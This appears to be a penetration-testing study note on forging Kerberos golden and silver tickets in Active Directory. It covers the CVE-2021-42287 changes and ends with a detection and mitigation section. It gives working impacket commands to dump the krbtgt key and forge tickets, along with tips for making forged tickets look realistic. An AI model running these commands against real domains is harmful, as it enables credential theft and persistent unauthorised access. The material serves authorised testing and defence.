---
lang: en
title: "Golden and silver tickets: what still works, and what gives them away"
date: 2026-12-27 11:40:00 +0100
categories: [OSCP Notes, Active Directory]
tags: [oscp, active-directory, kerberos, tickets]
description: "The key each ticket needs, the change that broke the old recipes, and the order in which to reset krbtgt."
---

## When to use this

A **golden ticket** comes after taking the domain, to show that access survives password changes. A **silver ticket** comes earlier, when you hold the key of a single service. In an assignment, both must be agreed beforehand: they are persistence techniques.

## Quick commands

The `krbtgt` key and the domain identifier:

```bash
impacket-secretsdump -just-dc-user krbtgt corp.local/admin:'password'@dc01.corp.local
impacket-lookupsid corp.local/user:'password'@dc01.corp.local 0
```

Golden ticket:

```bash
impacket-ticketer -aesKey <KRBTGT_AES256> -domain corp.local -domain-sid S-1-5-21-<DOMAIN> \
  -user-id 500 -duration 10 administrator
export KRB5CCNAME=administrator.ccache
impacket-smbclient -k -no-pass dc01.corp.local
```

Silver ticket, for one service on one machine:

```bash
impacket-ticketer -nthash <SERVICE_NT_HASH> -domain corp.local -domain-sid S-1-5-21-<DOMAIN> \
  -spn cifs/srv01.corp.local -user-id 500 -duration 10 administrator
export KRB5CCNAME=administrator.ccache
impacket-smbclient -k -no-pass srv01.corp.local
```

## How it works

Kerberos trusts a ticket because it is encrypted with a key that only the domain knows. Whoever holds the key writes the ticket they want.

| | Golden | Silver |
|---|---|---|
| Key | `krbtgt` | the service or machine account |
| Forged ticket | TGT | service ticket |
| Scope | the whole domain | this service, on this machine |
| Seen by the controller | yes, at each request | **no** |

### What changed in the domain

Since the updates for CVE-2021-42287, enforced in October 2022, a TGT states the identifier of the account that requested it, and the controller checks it. Two consequences:

- an **invented user name** no longer works: the account must exist and match `-user-id`;
- options that produce the old format, such as `-old-pac`, are **refused** by an updated controller.

A silver ticket does not go through the controller, so this check does not apply to it. The service itself can ask for one, but few do.

### Which key to use

The AES key is preferable to the NT hash. A ticket encrypted with RC4 stands out in a domain that uses AES, and may be refused. For a silver ticket, the key must be that of the account that **runs** the service: for `cifs/srv01`, the machine account `SRV01$`.

### Which service for which use

| Service | Gives |
|---|---|
| `cifs` | files and, for an administrator, remote services |
| `http` | WinRM, web applications |
| `mssqlsvc` | SQL Server |
| `ldap` on a controller | the directory, including replication |

### Reading a ticket before blaming it

Give it the key with `--aes` or `--rc4` to read the content:

```bash
impacket-describeTicket administrator.ccache
```

## Common mistakes

- **An IP address in the command.** Use the name in the ticket, in full.
- **The default duration.** Ten years: no real ticket looks like that. Set `-duration`, in hours.
- **A machine key that is too old.** Machine accounts change their password every 30 days, and the silver ticket dies with it.
- **`KRB_AP_ERR_MODIFIED`.** The key is not that of the account running the service.

## Detection and mitigation

- Reset the `krbtgt` password **twice**, because the domain also accepts the previous one. Wait for replication and for the lifetime of the tickets (10 hours by default) between the two.
- Before that, remove the path that led to `krbtgt`. Otherwise the new key will leave the same way.
- Look for service requests (4769) with no prior TGT request (4768), RC4 tickets in an AES domain, and abnormal durations.
- For silver tickets, compare logons on servers (4624) with the requests seen by the controllers: a missing request is the signal.
- Use gMSAs for services: their long passwords change on their own.

## References

- [KB5008380: PAC changes (Microsoft)](https://support.microsoft.com/topic/9dafac11-e0d0-4cb8-959a-143bd0201041)
- [Resetting krbtgt (Microsoft)](https://learn.microsoft.com/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-the-krbtgt-password)
- [MITRE ATT&CK T1558.001: Golden Ticket](https://attack.mitre.org/techniques/T1558/001/) and [T1558.002: Silver Ticket](https://attack.mitre.org/techniques/T1558/002/)
